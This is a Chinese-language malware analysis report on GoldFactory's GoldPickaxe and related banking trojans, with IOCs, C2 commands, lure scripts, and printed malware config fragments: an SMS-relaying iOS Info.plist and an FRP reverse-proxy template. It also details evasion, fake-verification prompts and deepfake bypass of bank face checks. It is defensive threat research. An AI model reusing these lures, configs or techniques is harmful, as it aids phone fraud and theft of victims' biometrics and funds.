# [事件] GoldPickaxe、GoldKefu 与 Taotie（GoldFactory 团伙）刷脸活体窃取木马

* **攻击类型**：高危权限诱导 · 跨平台（Android / iOS）银行木马、无障碍服务滥用、MDM 描述文件恶意下发、Voice Phishing（实时语音客服欺诈）与交互式刷脸活体诱采
* **活跃时间与地区**：2023 年年中至今（2023-10 首次披露 `GoldDigger`、2024-02 披露 `GoldPickaxe` 与 `GoldKefu`、2025-07 至 2026-02 爆发印尼 `Coretax` 行动、2026-07 出现 `GoldPickaxe` 新变种） · 初期聚焦越南与泰国，2025–2026 年扩展至印度尼西亚，并波及马来西亚、新加坡、菲律宾、美国、沙特阿拉伯与南非 · 披露定量指标：
  * `GoldDigger` 靶向 **50+ 款**越南金融/电子钱包/加密钱包应用，并内置 **40+ 款**移动杀毒软件屏蔽名单；`GoldDiggerPlus` 内嵌 `GoldKefu` 缩减为 **10 个**越南金融 WebFake 网页；`GoldPickaxe.Android` 早期即仿冒 **20+ 款**泰国政府、金融与公用事业应用。
  * 2024 年 2 月媒体披露一名越南公民因在假冒公共服务应用中按要求执行人脸识别扫描，被盗刷相当于 **40,000+ 美元**（报道提及 30 亿越南盾）存款。
  * 2025-07 至 2026-02 印尼 `Coretax` 假税务行动瞄准 **6,700 万**纳税人群体，在受监测银行客户端设备中的感染率约为 **0.025%**（每 1,000 台设备约 2.5 台），仅 2026 年 1 月估算直接损失与银行运营处置成本达 **33 万–34 万美元**；同一基础设施横跨 **16+ 个**政府与行业品牌（覆盖约 **2.87 亿**印尼人口），估算累计金融影响 **150 万–200 万美元**；跨国多地区外推年经济影响达 **600 万美元**。
  * 该行动共识别 **228 个**新样本（`Gigabud.RAT` **211 个**、`MMRat` **6 个**、`Taotie` **11 个**）及 **996 个**同源钓鱼 URL；在受 Group-IB 预测与行为防护覆盖的客户中，已感染设备的欺诈得手率被压低至 **0.027%**。
  * 2026-07 `GoldPickaxe` 仿冒「快播（KuaiBo）」行动在 **5 个国家**（印尼、马来西亚、美国、新加坡、沙特阿拉伯）捕获 **19 个**独立在野样本，内置 **118 款**印尼金融应用目标列表。
* **涉事软件与样本**：
  * **威胁团伙与家族**：华语背景有组织犯罪团伙 **GoldFactory** 旗下 `GoldDigger`、`GoldDiggerPlus`、`GoldKefu`（内嵌 `b.apk`）、`GoldPickaxe.iOS`、`GoldPickaxe.Android`，以及在共享 MaaS 基础设施上协同投递的 `Gigabud.RAT`、`MMRat` 与新分支 `Taotie（饕餮）`。
  * **仿冒应用与品牌**：泰国 `Digital Pension`（养老金）、其他泰国政务与公用事业应用（20+）；越南政府信息门户（`Vietnamese Government information portal`）与电力公司；印尼 `Coretax`（`DJP`）、`M-Pajak`、`OSS`、`Identitas Kependudukan Digital (Dukcapil)`、`FlyGaruda`、`Taspen`、`My Taspen Life 3.0`、`HiPajak`、`MyPertamina`、`M-Paspor`、`PajakInd`、`Otentikasi`、`Signal`、`JMO`、`MyASN`、`Andal by Taspen`、`PLN Mobile`（本地实样 `com.aa.bb`）；以及仿冒中国流媒体应用 **「快播（KuaiBo）」**。
  * **C2 与基础设施**：短字符 DGA 风格 `.cc` / `.xyz` 域名（注册商主要为 `Gname.com`），包括 `ks8cb[.]cc`、`ms2ve[.]cc`、`zu7kt[.]cc`、`hds6y[.]cc`、`smgeo[.]cc`、`wbke[.]cc`、`www[.]dg1e[.]com`、`t8bc[.]xyz`、`bv8k[.]xyz`、`hzc5[.]xyz`、`wsy6[.]xyz`、`r6go[.]xyz`、`msc4[.]xyz`、`wts3[.]xyz`、`qskm[.]xyz`、`tp7s[.]xyz`、`vki9[.]xyz`、`bgt6[.]xyz`、`gt6ss[.]xyz`；Coretax 行动域名包括 `pajak[.]abfigo[.]cc`、`coretax-pajak[.]online`、`coretax-pajakonline[.]com`、`coretax-peralihan[.]com`、`coretax-registrasi[.]com`、`coretax-sinkronisasi[.]com`、`coretax.skjgo[.]com`、`coretax.svzgo[.]cc`、`coretax.vfbgo[.]com`、`coretaxlayanan[.]com`、`coretaxonline-pajak[.]com`、`coretaxpelayan[.]com`、`coretaxpelayananonline[.]com`、`coretaxperalihan[.]com`、`djp.otuind[.]cc`、`newsss[.]cc`、`newsss[.]net`、`ngovsss[.]com`、`onlinecoretaxpelayanan[.]com`、`pajak.abbgo[.]cc`、`pajak.crxind[.]com`、`pajak.dkhid[.]cc`、`pajak.jvcid[.]com`、`pajak.ksjvgo[.]cc`、`pajak.mghgo[.]cc`、`pajak.mvzgo[.]cc`、`pajak.mzfgo[.]cc`、`pajak.nbvgo[.]com`、`pajak.nsbid[.]com`、`pajak.oeixgo[.]cc`、`pajak.wpiego[.]cc`、`pajak.yhvgo[.]com`、`pajakcoretax[.]com`、`pelayanan-coretax[.]com`、`pelayananonlinecoretax[.]com`、`pelayananonlinepajak[.]com`、`pembaharuan-coretax[.]com`、`peralihan-coretax[.]com`、`peralihancoretax[.]com`、`registrasi-coretax[.]com`、`sinkronisasicoretax[.]com`、`sss-cgov[.]com`、`sss-gov[.]com`、`sss-negov[.]com`、`sss.aqego[.]cc`、`sss.sksgo[.]cc`、`sss.slhgo[.]cc`、`sss.sligo[.]cc`、`sssnegov[.]com`、`verifikasi-coretax[.]com`、`verifikasicoretax[.]online`、`verifikasicoretaxonline[.]com`、`djp.dvhid[.]cc`、`sso-tha[.]com`、`sso-tha[.]net`、`taspen.xufgo[.]com`、`137.220.194[.]7`；通信机制采用 WebSocket（Android 端口 `8282`、iOS 端口 `8383`）+ HTTP JSON API + 阿里云对象存储（Alibaba Cloud Storage），并搭配 `Simple Realtime Server (SRS)` 6.0.59（`rtmp://18.142.163[.]73:1935/live/`、`18[.]143[.]229[.]200`）与 `Agora SDK` 进行音视频流传输。
  * **高危权限与系统能力**：Android `BIND_ACCESSIBILITY_SERVICE`、`SYSTEM_ALERT_WINDOW`（`MANAGE_OVERLAY_PERMISSION`）、`BIND_DEVICE_ADMIN`、`READ_SMS`、`RECEIVE_SMS`、`SEND_SMS`、`CAMERA`、`RECORD_AUDIO`、`READ_CONTACTS`、`WRITE_CONTACTS`、`CALL_PHONE`、`QUERY_ALL_PACKAGES`、`PACKAGE_USAGE_STATS`、`REQUEST_IGNORE_BATTERY_OPTIMIZATIONS`、`READ_EXTERNAL_STORAGE`、`MediaProjection`、Android `SessionInstaller` API；iOS 滥用 `TestFlight`、企业级 **MDM 描述文件** 与 `com.apple.identitylookup.message-filter`（`ILMessageFilterExtensionNetworkURL`）短信过滤扩展。
  * **关键样本哈希（SHA-256 / SHA-1）**：
    * `GoldPickaxe.iOS` SHA-256：`4571f8c8560a8a66a90763d7236f55273750cf8dd8f4fdf443b5a07d7a93a3df`
    * `GoldPickaxe.Android`（本地已核验实样，`com.lsewzhl.evzhtsy` / `Digital Pension`）SHA-256：`b72d9a6bd2c350f47c06dfa443ff7baa59eed090ead34bd553c0298ad6631875`
      * 本地样本总库：`样本总库_All_Samples/01_高危权限诱导_Permission_Inducement/Android/malicious_samples/raw_archives/GoldPickaxe_b72d9a6bd2c3_b72d9a6bd2c350f47c06dfa443ff7baa59eed090ead34bd553c0298ad6631875.zip`；`样本总库_All_Samples/01_高危权限诱导_Permission_Inducement/Android/malicious_samples/payloads/GoldPickaxe_b72d9a6bd2c350f4.apk`
    * `GoldDigger`（Group-IB 报告）SHA-256：`d8834a21bc70fbe202cb7c865d97301540d4c27741380e877551e35be1b7276b`
    * `GoldDigger`（本地已核验实样，`com.aa.bb` / `PLN Mobile` / `pln_mobile.apk`）SHA-256：`bba9bc21a322ea0e1737c5fa64057d12f133a3ebed6007ffed979b3d6099f6aa`
      * 本地样本总库：`样本总库_All_Samples/01_高危权限诱导_Permission_Inducement/Android/malicious_samples/raw_archives/GoldDigger_bba9bc21a322_bba9bc21a322ea0e1737c5fa64057d12f133a3ebed6007ffed979b3d6099f6aa.zip`；`样本总库_All_Samples/01_高危权限诱导_Permission_Inducement/Android/malicious_samples/payloads/GoldDigger_bba9bc21a322ea0e.apk`
    * `GoldDiggerPlus`（内嵌 `GoldKefu`）SHA-256：`b5dd9b71d2a359450d590bcd924ff3e52eb51916635f7731331ab7218b69f3b9`
    * 印尼 `Coretax` 行动部分代表样本（SHA-1）：`Gigabud.RAT`（`004d80e0efe9ea4d572350e8ce4771dfa432f0a2`、`00fcb2abd35049ad3cc9a8a3e1aaba156c0770cf` 等 211 例）、`MMRat`（`3f018345d993d0d8fd778c7f6f4667cc0e974dd4`、`49acba8d46b57fdd324f32735e0052750f51b844` 等 6 例）、`Taotie`（`fd09c9c916436e13da1c204f1f4c276c159f198a`、`2a954c7c1d764493abc285c34e47525c211fe768`、`4bb5c9382fe37012017c88c6ac90afa2efeb2cbc`、`3bb475b9de75a5f1c6a941210b88b0c0f55f7005`、`3106aa0c8b260e36ece48b8a681353de76d69ca9`、`4911144aea43d00f6c7150766e4c0ab29c93d06e`、`9aab26a308f86ca137e6d6c171568a442e38abb6`、`f6627863f81cac5bf01664232473da47146f9d4c`、`075d8eeb5552da8524eb14a6ed72416e6e956aa3`、`c74dbe25d81bbe3c5e6177049ee393f6657fb799`、`cf9b8f3f1f795c3bdf0c14af66904ce8e2b95fff` 共 11 例）。

---

### 攻击链路完整还原（按阶段融合：行为序列 × 真实诱骗原话 × 对应实景截图）

#### 阶段 1：接触与引流（政务/税务/电费退税钓鱼与流媒体诱饵）

* **行为序列与强迫交互**：
  1. **预先掌握被害人身份信息（PII）**：在泰国（2023-11 起）与印尼（2025-07 起）案例中，攻击者事先掌握被害人真实姓名、联系方式及家庭状况等个人资料，冒充泰国财政部会计总署、银行客服或印尼税务局（DJP）官员，借此显著提升话术可信度。
  2. **短信（Smishing）与即时通讯（LINE / WhatsApp）双向引流**：
     * **泰国养老金与电费退税骗局**：攻击者群发泰语垃圾短信，声称被害人可办理「电费退税」或家中有长辈符合「额外养老金（Digital Pension）」领取资格；被害人点击短信链接后，页面跳转诱导添加冒充政府人员的 **LINE** 好友，由当地语种话务员在 LINE 内一对一指导后续安装（感染后攻击者会清除本机聊天记录以毁灭证据）。
     * **印尼 Coretax 报税季行动**：利用 2026 年 1 月印尼报税季且官方 Coretax（`coretaxdjp.pajak.go.id`）当时仅提供网页版而无官方 App 的信息差，通过伪装 DJP 税务官员的 WhatsApp 账号及钓鱼短信发送短寿命下载链接（如 `pajak[.]abfigo[.]cc`）。
     * **2026-07 仿冒「快播（KuaiBo）」引流变体**：搭建仿冒中国流媒体播放器「快播（KuaiBo）」的钓鱼站点，承诺免费观看/下载视频内容，诱导东南亚及多国用户下载伪装客户端。
* **真实诱骗原话 / 界面文案**：

> **【原文转述话术】**
> * **泰国养老金/退税引流**：冒充泰国财政部工作人员，在短信与 LINE 中宣称收件人年长亲属「符合额外养老金福利领取资格」，或声称「可申领电费退税」，要求加好友并按步骤安装官方 `Digital Pension` 应用。
> * **印尼 Coretax 引流**：冒充印尼税务局（DJP）税务专员通过 WhatsApp 与短信发送所谓 `Coretax` 手机客户端安装链接，结合报税季制造必须立即办理的紧迫感。
> * **流媒体落地页诱饵**：以仿冒「快播（KuaiBo）」网站承诺免费使用视频播放与流媒体资源，诱导点击下载安装包。

#### 阶段 2：诱导进入与下载 / 侧载（跨平台绕过应用商店与系统侧载限制）

* **行为序列与强迫交互**：
  1. **Android 侧载链（假冒 Google Play 落地页与两阶段 `SessionInstaller` 投递）**：
     * 钓鱼页面使用 User-Agent 检测脚本：若识别到苹果设备访问某些仅面向 Android 的落地页，页面会直接留白不显示；Android 访客点击右侧悬浮窗后从 `/image` 路径或高仿 **Google Play 商店页面**下载 APK。
     * 在 `GoldDiggerPlus` 阶段，主包安装后再静默或诱导安装内嵌的 `b.apk`（`GoldKefu`）；在 `GoldPickaxe.Android` 中支持通过 `/api/app/getBPackageUrl` 与 `install` 指令远程拉取安装第二阶段组件。
     * 在 **2026-07 `GoldPickaxe` 变种**中，采用三阶段投递链：用户先手动安装一个几乎不含明显恶意代码的轻量 **Dropper APK** 规避静态扫描；随后 Dropper 调用系统合法的 **`SessionInstaller` API** 请求安装并部署第二阶段加密载荷 APK，借此绕过 Android 13+ 对常规侧载应用开启无障碍服务的「受限设置（Restricted Settings）」封锁。
  2. **iOS 侧载链（TestFlight 过渡至恶意 MDM 描述文件接管）**：
     * **早期（TestFlight 滥用）**：向受害者发送带有苹果官方域名的邀请链接 `https://testflight.apple.com/join/<ID>`，利用受害者对 `apple.com` 的信任完成 `GoldPickaxe.iOS` 安装。
     * **中期演化（MDM 描述文件全权接管）**：当恶意应用被 Apple TestFlight 审核下架后，团伙改为在钓鱼网页发布图文并茂的泰语安装指南，引导被害人在 Safari 中按五步操作：（1）打开恶意网址；（2）允许网站下载配置描述文件（Configuration Profile）；（3）进入系统设置点击信任该配置；（4）由 Safari 自动跳转回对应 URL；（5）授权安装恶意 **MDM 描述文件**。一旦安装，攻击者即获得远程设备管理权限，借此下发并安装 `GoldPickaxe.iOS`（伪装为泰国政府服务 App）。
* **真实诱骗原话 / 界面文案**：
  * 原文未披露本阶段具体逐字按钮文案（钓鱼网页内为泰语/印尼语 MDM 描述文件五步安装指引及系统 `SessionInstaller` 安装确认框）。

#### 阶段 3：端内强迫交互与权限诱导 / 假客服恐吓与活体诱采

* **行为序列与强迫交互**：
  1. **假登录与设密筛选真实受害者**：
     * 打开仿冒的 `Digital Pension`（或本地实样 `PLN Mobile` `com.aa.bb`）后，首先弹出登录页要求输入用户名、手机号与密码（甚至在 `Digital Pension` 设定密码页专门校验「不得输入连续数字」），通过 `/api/app/login` 回传。团伙借此过滤安全研究人员与沙箱，并依据手机号关联受害者名下真实银行账户。
  2. **官方政务长文掩护开启无障碍服务 / iOS 短信过滤扩展**：
     * 登录提交后，Android 端弹出系统设置跳转，诱导为 `Digital Pension`（或 `PLN Mobile`）开启 **Accessibility Service（无障碍服务）**。在实测样本 `com.lsewzhl.evzhtsy` 中，无障碍配置文件 `res/xml/dmh.xml` 的 `android:description`（`yq1`）整段抄袭泰国会计总署官方政务职能简介，绝口不提任何读屏或模拟点击需求，诱骗中老年受害者点击「允许」。
     * 开启无障碍后，木马自动模拟点击给自己授予通知、忽略电池优化、悬浮窗（`SYSTEM_ALERT_WINDOW`）、短信读写、从最近任务隐藏，并关闭 Google Play Protect（`googleplay_auth` 指令）；`GoldDigger` 还会拦截 40+ 款移动杀毒软件，一旦打开即强行跳回桌面。
     * 在 **iOS 端**，引导受害人进入系统设置手动启用恶意应用自带的 **短信过滤扩展（Message Filter Extension）**，从而获得来自非通讯录陌生号码（含银行短信）的转发读取权限。
  3. **假冒银行客服威胁弹窗 + 排班制实时通话（`GoldKefu`）与 Coretax 假税官催缴（Vishing）**：
     * **`GoldKefu` 恐吓弹窗与客服排班**：C2 下发 `send_call` 指令在屏幕弹出假银行安全告警（默认文案称有 300 万泰铢正在转出），诱骗点击「联系银行客服」。点击后木马先请求 `/api/app/getworktime` 与 `/api/app/idleuser` 检查当前是否在团伙工作时间（代码写死 **GMT+8** 时区）及是否有空闲话务员，确认后通过 **Agora SDK** 建立仿冒银行来电界面的实时语音通话；若受害人关闭弹窗，木马立即向 C2 回传 `"用户主动关闭短信，但是能确认用户已读，可考虑主动出击"`，由话务员直接外呼施压。若受害人试图打开真银行 App，木马触发 `lock_map` 拦截并弹出「账户异常已开启保护模式」假冻结告警，或以 WebFake 覆盖层（每 500ms 轮询前台应用）截获凭据。
     * **Coretax 假税官通话与录屏**：假税务局人员在设备短暂黑屏卡顿后致电被害人，声称其存在未缴税款并限期立即缴清；在语音施压引导「在线缴税」打开银行 App 期间，木马后台持续执行 `screen_recording` / `MediaProjection` 录屏（`screen_share_true`）与无障碍节点抓取，实时捕获银行账号、密码与 OTP。
  4. **强制降级锁屏套取 PIN（2026-07 `GoldPickaxe`）**：
     * 针对现代手机默认启用系统级人脸解锁的特点，2026 年变种接收 `disable_face_true` 指令劫持相机以禁用设备原生面部识别，迫使系统回退到数字 PIN 或手势解锁，随后通过 `four_password` 弹出高仿锁屏校验界面与按键记录窃取锁屏口令。
  5. **诱导拍摄身份证件与「故意报错重录」全套活体视频**：
     * 接收 `upload_idcard` 指令后，弹出仿冒政府/银行实名核验页面（如 `IdentityVerifyPhotoActivity` 或印尼部委仿冒页 `PermissionsActivity`），要求分别拍摄或从相册上传身份证正反面。
     * 接收 `face` 指令后，调用前端摄像头与 **Google ML Kit** 引导受害者完成全套活体动作（保持相机稳定、眨眼、微笑、向左转头、向右转头、低头、抬头、张嘴）。攻击者还会故意下发 `face_video_judu` 指令制造「人脸识别失败」假象，诱导受害人在不同光线和角度下反复重录多遍超清面部视频，直至下发 `face_video_accept` 模拟核验通过，期间可配合 `sunlight` / `upgrade` / `night` 黑屏或伪造「系统更新」全屏遮罩隐藏后台恶意点击。
     * 此外，2026-07 变种还可通过 `injection_app` 指令读取本机已安装目标银行 App 的高清图标转为 Bitmap 嵌入仿冒 `AppDialog` 对话框，诱骗点击 `OK` 后跳转至 C2 指定的恶意网页。
* **真实诱骗原话 / 界面文案**：

> **【伪装官方政务无障碍说明文案（本地实样 `com.lsewzhl.evzhtsy` / `res/xml/dmh.xml` -> `yq1`）】**
> * `"DigitalPensionคือแอพพลิเคชั่นจากกรมบัญชีกลางพัฒนาระบบบำเหน็จบำนาญและสวัสดิการรักษาพยาบาล (Digital Pension) เพื่อบูรณาการฐานข้อมูลภาครัฐ ปรับปรุงระบบการสั่งจ่ายและการจ่ายตรงเบี้ยหวัด บำเหน็จบำนาญ และเงินอื่นในลักษณะเดียวกัน รวมถึงเชื่อมโยงข้อมูลจากระบบจ่ายตรงเงินเดือน..."`（直译：DigitalPension 是由泰国会计总署开发的养老金与医疗福利系统应用程序，用于整合政府数据库、改进津贴、退休金及同类款项的直接发放流程，并对接薪资直发系统……）
>
> **【仿冒印尼电力官方应用登录界面文案（本地实样 `com.aa.bb` / `PLN Mobile`）】**
> * `"Hai, Electrizen!"`（你好，Electrizen！）
> * `"Selamat datang di PLN Mobiles"`（欢迎来到 PLN Mobiles）
> * `"Silakan masukkan nomor ponsel Anda"`（请输入您的手机号码）
> * `"Silakan masukkan kata sandi Anda"`（请输入您的密码）
> * `"Gabung"`（加入/登录）
>
> **【GoldKefu 假银行大额转账恐吓与冻结弹窗（报告译自内置中文默认文案）】**
> * `"3 million Thai baht has been transferred to another person. The transaction will be completed in 10 minutes and if the transaction is not done by you, please contact bank customer service."`（直译：300 万泰铢已转账给他人。交易将在 10 分钟内完成，如非您本人操作，请联系银行客服。）
> * `"Your bank account is in an unusual state. The protected mode is switched on. You can contact the bank customer service to unfreeze your account."`（直译：您的银行账户处于异常状态。保护模式已开启。您可联系银行客服解冻账户。）
>
> **【GoldPickaxe 刷脸活体采集引导原话】**
> * `"Please hold the camera steady"`（请保持相机稳定）
> * `"Please blink"`（请眨眼）
>
> **【原文转述话术】**
> * **全套活体动作与故意报错重录**：Android 端界面还会依次提示微笑、向左转头、向右转头、低头、抬头及张嘴；通过 `face_video_judu` 指令向受害人显示「人脸识别失败」提示以反复重录，直至收到 `face_video_accept` 才显示验证成功。
> * **假系统更新遮罩**：下发 `upgrade` / `sunlight` / `night` 指令后，屏幕显示纯黑遮罩或伪装系统正在更新/使用中的界面（`Display that the system is in use and do not use mobile phones` / `fake system update interfaces`），掩护后台操作。
> * **印尼假税务官员语音施压**：冒充印尼税务局（DJP）官员在电话中宣称被害人存在「逾期未缴税款」，利用权威与紧迫感施压被害人按其口头指引立即打开银行 App 完成「缴税」操作。

![阶段 3 实景（本机实拍）：GoldDigger 实样 com.aa.bb 仿冒 PLN Mobile 登录诱骗界面](../../../../assets/samples/android/bba9bc21a322_emu_step1.png)

#### 阶段 4：窃密回传、AI 换脸与异地盗刷收割

* **行为序列与强迫交互**：
  1. **全量敏感资产回传**：受害人录制的面部视频、身份证正反面照片、`album` 指令窃取的最近 100 张（`GoldPickaxe.Android`）或 10 张（`GoldKefu`）相册照片、短信 OTP、通讯录、通话记录、屏幕节点 JSON（每 800ms 同步一次）与锁屏口令，经加密 HTTP API 上传至 C2 及团伙租用的 **阿里云对象存储（Alibaba Cloud Storage）**。
  2. **本地 SOCKS5 + FRP 内网穿透借用受害人网络指纹**：`GoldPickaxe.iOS` 与 `GoldPickaxe.Android` 均在受害机本地启动轻量级 **MicroSocks** SOCKS5 代理（监听 `127.0.0.1:1081`），并从 `/api/apple/getfrpconfig` 或 `/api/app/getfrpconfig` 拉取配置写入 `newconfig.ini` / `config.ini`，利用 Go 语言编写的 **Fast Reverse Proxy（FRP）** 将代理穿透至攻击者服务器，从而以受害人手机的真实出口 IP 与网络环境发起银行业务请求，规避风控反欺诈规则。
  3. **AI Deepfake 换脸注入绕过银行生物核验**：为应对泰国央行自 2023 年 7 月起强制实施的「单笔转账 ≥ 50,000 泰铢（约 1,430 美元）或单日累计 > 200,000 泰铢须经人脸识别核验」规定（以及越南央行 2024 年推进的转账人脸认证），攻击者**不在受害人手机上直接发起本地转账**，而是将窃取的多角度人脸视频与证件照输入 **AI 换脸（Deepfake）服务**，在**攻击者自持的 Android 真机**上安装目标银行 App 并通过虚拟摄像头注入换脸视频流，同时配合 `GoldPickaxe` 转发或无障碍截获的短信 OTP 与 FRP 代理网络，在后台静默完成大额转账盗刷，最后经跨境洗钱网络转移赃款。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段具体话术（此时已进入后台静默代理与攻击者自有设备上的异地盗刷环节）。

---

### 真实样本静态逆向与代码对抗特征

1. **核心对抗与免杀特征（2026-07 `GoldPickaxe` 与 `GoldDigger` 系列）**：
   * **隐身与防静态分析**：Payload 包故意在 `AndroidManifest.xml` 中省去 `android.intent.action.MAIN` 与 `android.intent.category.LAUNCHER` 过滤器，使桌面无图标、常规沙箱无法直接拉起入口（需由父级 Dropper 激活）；早期 `GoldDigger` 使用 **Virbox Protector** 加壳并对 Android BinaryXML 头部畸形篡改以致 JADX / Apktool 解析崩溃；2026-07 `GoldPickaxe` 改用将加密 DEX 藏于 `payload_dex.bin` 并从包内 `dex_IV.bin`、`dex_key.bin` 读取 AES 密钥与 IV 动态加载（DCL）。
   * **向后兼容的 `activity-alias` 伪装映射（2026-07 `GoldPickaxe`）**：新版本虽然更换主包名至 `com.sup.hop.*`，仍通过 `activity-alias` 保留旧版 `com.go.*` 组件路径对接：
```xml
<activity-alias
    android:name="com.go.control.IdentityVerifyPhotoActivity"
    android:targetActivity="com.sup.hop.ui.activity.IdentityVerifyPhotoActivity"/>

<activity-alias
    android:name="com.go.Permissions"
    android:targetActivity="com.sup.hop.ui.activity.PermissionsActivity"/>
```
   * **动态时间戳 IV 网络流量加密**：2026-07 变种引入原生共享库 `libnaLib.so` 执行 AES 流量加密，并利用每次请求的时间戳实时生成动态 IV。

2. **iOS `GoldPickaxe` 短信过滤扩展与 FRP 反向代理配置（Group-IB 报告）**：
   * 滥用 `com.apple.identitylookup.message-filter` 扩展将陌生号码短信中继至 C2 `/api/apple/sms_` 接口（`Info.plist`）：
```xml
<key>NSExtension</key>
<dict>
    <key>NSExtensionPrincipalClass</key>
    <string>MessageFilterExtension</string>
    <key>NSExtensionAttributes</key>
    <dict>
        <key>ILMessageFilterExtensionNetworkURL</key>
        <string>https://REDACTED/api/apple/sms_</string>
    </dict>
    <key>NSExtensionPointIdentifier</key>
    <string>com.apple.identitylookup.message-filter</string>
</dict>
```
   * 本地 `127.0.0.1:1081` MicroSocks 与 FRP 客户端模板（`newconfig.ini`）：
```ini
[common]
server_addr = #server_addr
server_port = #server_port
token = #token

[#adid]
type = tcp
local_ip = 127.0.0.1
local_port = 1081
remote_port = #remote_port
```

3. **华语开发团伙代码与钓鱼页残留特征**：
   * `GoldPickaxe.iOS` 日志含简体中文调试字符串（如 `上传失败: %@`、`上传文件进度: %f`、`收到消息: %@`、`断开重连，websocket is disconnected: %@`、`转换失败: %@`）；`GoldKefu` 关闭告警回调含 `"用户主动关闭短信，但是能确认用户已读，可考虑主动出击"`；Coretax 钓鱼域名 `pajak[.]abfigo[.]cc` 前端源码含中文注释 `// 或者 append 到任何需要的父元素` 与 `console.error('获取数据失败:', error);`；本地实样 `com.lsewzhl.evzhtsy` 注册的无障碍服务类名为 **`com.ojbk.mookno.service.HelpService`**（含中文网络词根 `ojbk`）。

4. **本地已落盘实样静态特征摘要**：
   * **`GoldDigger` / `com.aa.bb`（`PLN Mobile`，SHA-256 `bba9bc21a322ea0e1737c5fa64057d12f133a3ebed6007ffed979b3d6099f6aa`）**：未加壳（含 3 个 DEX 共 14,987,168 字节，`minSdk=26` / `targetSdk=32`），声明 `BIND_ACCESSIBILITY_SERVICE`、`BIND_DEVICE_ADMIN`、`SYSTEM_ALERT_WINDOW`、`MediaProjection`、`CALL_PHONE`、`CAMERA`、`RECORD_AUDIO`、`READ_SMS`、`RECEIVE_SMS`、`SEND_SMS`、`READ_CONTACTS`、`QUERY_ALL_PACKAGES`、`REQUEST_IGNORE_BATTERY_OPTIMIZATIONS`，注册 `res/xml/touch_accessibility_service_config.xml`，包含 `UploadIDPhotosActivity`、`SettingSafePwdActivity`、`SettingInquirePwdActivity`、`DisplayService`、`CameraService`、`AudioService` 及保活组件 `asd.kkdaemon.core.SupportWorkerService`。
   * **`GoldPickaxe` / `com.lsewzhl.evzhtsy`（`Digital Pension`，SHA-256 `b72d9a6bd2c350f47c06dfa443ff7baa59eed090ead34bd553c0298ad6631875`）**：未加壳（1 个 DEX 5,318,140 字节，`targetSdk=32`），声明 `BIND_ACCESSIBILITY_SERVICE`、`PACKAGE_USAGE_STATS`、`QUERY_ALL_PACKAGES`、`READ_SMS`、`RECEIVE_SMS`、`SEND_SMS`（含 14 份内嵌 HTML/JS 资产），注册无障碍服务 `com.ojbk.mookno.service.HelpService`（绑定 `res/xml/dmh.xml`）。

---

### 来源清单（权威网页 + 真实样本归档）

* **权威网页报告**：
  * [Group-IB: GoldFactory — First iOS Trojan Collecting Facial Recognition Data (2024-02-15)](https://www.group-ib.com/blog/goldfactory-ios-trojan)
  * [Group-IB: Beyond Tax Returns — Shared GoldFactory Infrastructure & Taotie in Indonesia Coretax (2026-02-19)](https://www.group-ib.com/blog/indonesia-tax-impersonation-goldfactory-malware)
  * [Zimperium zLabs: GoldPickaxe Returns — Biometric Information as Important as Money (2026-07-09)](https://zimperium.com/blog/goldpickaxe-returns-when-your-biometric-information-is-as-important-as-your-money)
  * [Zimperium GitHub IOC: 2026-07-GoldPickaxe APK Hashes & C2 Commands](https://github.com/Zimperium/IOC/tree/master/2026-07-GoldPickaxe)
* **真实下载样本**：
  * `GoldDigger`（`com.aa.bb` / `PLN Mobile`）：[MalwareBazaar](https://bazaar.abuse.ch/sample/bba9bc21a322ea0e1737c5fa64057d12f133a3ebed6007ffed979b3d6099f6aa/) | SHA-256 `bba9bc21a322ea0e1737c5fa64057d12f133a3ebed6007ffed979b3d6099f6aa` | 本地归档：`样本总库_All_Samples/01_高危权限诱导_Permission_Inducement/Android/malicious_samples/raw_archives/GoldDigger_bba9bc21a322_bba9bc21a322ea0e1737c5fa64057d12f133a3ebed6007ffed979b3d6099f6aa.zip`、`样本总库_All_Samples/01_高危权限诱导_Permission_Inducement/Android/malicious_samples/payloads/GoldDigger_bba9bc21a322ea0e.apk`
  * `GoldPickaxe`（`com.lsewzhl.evzhtsy` / `Digital Pension`）：SHA-256 `b72d9a6bd2c350f47c06dfa443ff7baa59eed090ead34bd553c0298ad6631875` | 本地归档：`样本总库_All_Samples/01_高危权限诱导_Permission_Inducement/Android/malicious_samples/raw_archives/GoldPickaxe_b72d9a6bd2c3_b72d9a6bd2c350f47c06dfa443ff7baa59eed090ead34bd553c0298ad6631875.zip`、`样本总库_All_Samples/01_高危权限诱导_Permission_Inducement/Android/malicious_samples/payloads/GoldPickaxe_b72d9a6bd2c350f4.apk`
* [GoldFactory Threat Actor Profile and APAC Biometric Theft Campaigns - Group-IB](https://www.group-ib.com/masked-actors/goldfactory)
